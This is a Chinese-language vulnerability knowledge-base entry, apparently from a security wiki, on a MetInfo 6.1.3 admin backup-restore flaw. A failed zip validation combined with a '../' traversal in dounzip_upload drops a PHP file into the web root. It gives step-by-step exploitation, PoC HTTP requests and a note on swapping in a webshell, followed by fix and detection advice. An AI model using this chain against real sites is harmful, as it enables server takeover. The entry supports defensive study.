---
id: web-generic-file-upload-metinfo-databack-zip-validation-dounzip-traversal
title: MetInfo 6.1.3 后台备份恢复 getshell：uploadify.php zip 非 sql 校验失效残留含 PHP 的压缩包 + dounzip_upload file=../ 跨目录解压到 Web 目录
type: scenario
domain: web
path: web/generic/file-upload
technique: metinfo-databack-zip-validation-fail-dounzip-traversal-getshell
tags:
- php
- metinfo
- cms
- file-upload
- zip
- path-traversal
- unzip
- webshell
- admin
cve: []
severity: high
confidence: high
affected_versions: 6.1.3
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1342
  verified_at: '2026-12-17T03:07:39+08:00'
  notes: 已对照原文与图 04-13 核对：uploadify.php type=sql 中 if($houzui!="sql") 走 ZipArchive deleteName、close 失败 echo 后 exit 的上传校验、$archive->extract(PCLZIP_OPT_PATH,"../databack")，及 dounzip_upload file=../sql/11.zip 的 extractTo(PATH_WEB) 与 {"status":1,"data":"解压成功"} 响应一致；已修正：11.php 落地为网站根目录 PATH_WEB（与 index.php 同级，截图 URL 为 172.20.10.2/***info/11.php）而非 admin 目录，弹窗截图的上传文件名为 22.zip；affected_versions 6.1.3 依据截图保留；未在本机复跑
url: /docs/web/generic/file-upload/web-generic-file-upload-metinfo-databack-zip-validation-dounzip-traversal/
draft: false
kb_aliases:
- MetInfo 后台 getshell
- uploadify type=sql zip
- dounzip_upload 跨目录解压
- 备份上传非 sql 文件
- databack 解压 getshell
---

## 一句话结论

MetInfo 后台备份恢复的两处缺陷组合可 getshell：`uploadify.php?type=sql` 上传 zip 时，对包内非 `.sql` 条目调用 `ZipArchive->deleteName()`，但 `close()` 失败分支只 `echo` “上传的压缩包包含非sql文件” 后 `exit`，已上传的含 PHP 的 zip（如 `11.zip` 内 `11.php`）仍留在 `../databack/sql/`；再调 `dounzip_upload` 且 `file=../sql/11.zip`（`file` 不过滤 `../`），`ZipArchive->extractTo(PATH_WEB)` 把该 zip 解压到 Web 目录，访问 `11.php` 执行 `phpinfo()` 成功 getshell。

## 原理

- **上传分支（`admin/include/uploadify.php`，type=sql）**：`$filetype=explode('.',$_FILES['Filedata']['name'])`，末段为 `zip` 时 `new upfile('sql,zip','../databack/sql/','','')` 把压缩包存到 `../databack/sql/<name>.zip`（同名已存在则前缀 `metinfo_`）。随后 `PclZip` `listContent()` 遍历条目：`$houzui = explode('.', $value['filename'])` 取最后一段，`if($houzui!="sql")` 时用 `ZipArchive` 打开同一 zip、`deleteName($value['filename'])`，并 `if(!$zip->close()){ echo $lang_upload_descript1_v6; exit; }`。整个校验在发现非 sql 文件后没有删除已上传 zip 或回滚；原文实测上传含 `11.php` 的 `22.zip`（截图请求 filename="22.zip"）时页面弹出“上传的压缩包包含非sql文件”，但上传已完成、zip 留在 `../databack/sql/`（目录中 11.zip、22.zip 均可见），即非 sql 文件未被有效拦截——上传逻辑判断存在问题，可通过 zip 上传任意文件。循环正常结束才会 `$archive->extract(PCLZIP_OPT_PATH, '../databack')`。
- **解压分支（`dounzip_upload`）**：`$file = $_M['form']['file']; $zipname = PATH_WEB_ADMIN_FILE.'/databack/upload/'.$file;` 未过滤 `../`；`file_exists` 后 `rename(PATH_WEB.'upload', PATH_WEB.'upload'.date('Ymd'))`，再 `$zip = new ZipArchive; $zip->open($zipname)` → `$zip->extractTo(PATH_WEB)` → `response($_M['word']['webupate3'],1)`（解压成功）。传 `file=../sql/11.zip` 时 `$zipname` 指向 `.../admin/databack/sql/11.zip`，把上一步留存的 zip 解压到 `PATH_WEB`（原文截图 `11.php` 落到网站根目录 PATH_WEB，与 index.php 同级）。
- **组合**：上传把含 PHP 的 zip 放到服务器 `databack/sql/`，跨目录解压把它释放到 Web 可访问目录 → 直接访问新落地的 `.php` 执行（原文截图访问 URL 为 `172.20.10.2/***info/11.php`，即 `PATH_WEB/11.php`，输出 PHP 5.5.38 的 phpinfo）。

## 触发条件

- 已有后台管理员会话（两个接口均在后台，需登录；原文经存储型 XSS 盗取管理员 cookie 获得）。
- PHP 启用 ZipArchive 且 MetInfo 自带 `pclzip.lib.php`；`type=sql` 的备份上传入口可用（默认 type 为 sql）。
- `databack/sql/`、`databack/upload/` 对 Web 进程可写，解压目标 `PATH_WEB` 下的 `.php` 可被 Web 解析。
- `file` 参数未被 WAF 拦截 `../`。

## 利用步骤

1. 制作 `11.zip`，包内放 `11.php`（内容 `<?php phpinfo(); ?>`）。
2. 后台抓取备份上传请求并替换文件：`POST /admin/include/uploadify.php?type=sql&...`（multipart 字段名 `Filedata`，文件名 `11.zip`）→ 服务端保存到 `../databack/sql/11.zip`，弹“上传的压缩包包含非sql文件”，但 zip 已留存。
3. 调用解压：`GET /admin/index.php?lang=cn&anyid=13&n=databack&c=index&a=dounzip_upload&file=../sql/11.zip` → 响应 `{"status":1,"data":"解压成功"}`，`11.php` 出现在网站根目录（与 index.php 同级，目录树可见）。
4. `GET /<站点目录>/11.php`（即 PATH_WEB/11.php）→ 输出 phpinfo，确认 getshell；把 `11.php` 换成一句话木马即可接管。

## PoC

```http
POST /admin/include/uploadify.php?type=sql&... HTTP/1.1
Host: <target>
Content-Type: multipart/form-data; boundary=----X
Cookie: <admin session>

------X
Content-Disposition: form-data; name="Filedata"; filename="11.zip"
Content-Type: application/octet-stream

PK... (zip 内含 11.php: <?php phpinfo(); ?>)
------X--
```

```http
GET /admin/index.php?lang=cn&anyid=13&n=databack&c=index&a=dounzip_upload&file=../sql/11.zip HTTP/1.1
Host: <target>
Cookie: <admin session>

HTTP/1.1 200 OK
{"status":1,"data":"解压成功"}
```

说明：原文在 Windows + Apache/PHP 5.5.38 的 MetInfo 6.1.3 环境复现，`GET /<站点目录>/11.php`（PATH_WEB 下）输出 phpinfo；未在本机复跑。

## 变体与关联

- 变体：zip 内文件名/目录结构随意；`file` 的 `../` 层数按 `databack/upload/` 到目标 zip 的位置调整；服务器上任意可读 zip（如其它备份包）也可被解压到 Web 目录。
- 关联：[[web-generic-file-upload-atutor-language-import-zip-extract-webshell]]（PclZip 解压不校验包内文件）、[[web-generic-file-upload-thinkphp-admin-upload-unzip-webshell]]（后台 ZIP 上传 + 任意解压）、[[web-generic-file-upload-yuyuecms-plugin-theme-zip-unzip-webshell]]、同 CMS 的 [[web-php-rce-metinfo-ob-destruct-controlled-echo-file-write-webshell]]、[[web-php-metinfo-dodelete-zip-backslash-unlink-traversal]]（同后台 databack 的任意文件删除）、[[web-generic-xss-metinfo-var-overwrite-url-array-met-adminfile-stored-xss]]（拿后台权限的前置 XSS）。
- 边界：上传逻辑真正删除非 sql 文件并回滚/终止、`file` 过滤 `../`、无 ZipArchive、目标目录禁止 PHP 解析时该链失效。

## 检测与防御

- **修复**：上传校验发现非 sql 条目时删除已上传 zip 并终止，不在失败路径只 `echo + exit`；`file` 只接受白名单文件名，`realpath()` 校验源 zip 必须在 `databack/upload/` 内；解压功能拒绝 `..`。
- **加固**：备份/上传目录移出 Web 根或禁止 PHP 解析；后台强口令与二次认证、限制来源。
- **检测**：`uploadify.php?type=sql` 上传 zip 且响应提示含非 sql 文件；`dounzip_upload` 的 `file` 出现 `../`、`..%2f` 等穿越特征；`databack/sql/` 出现含 `.php` 条目的 zip 及随后 Web 目录新增 `.php` 被访问。
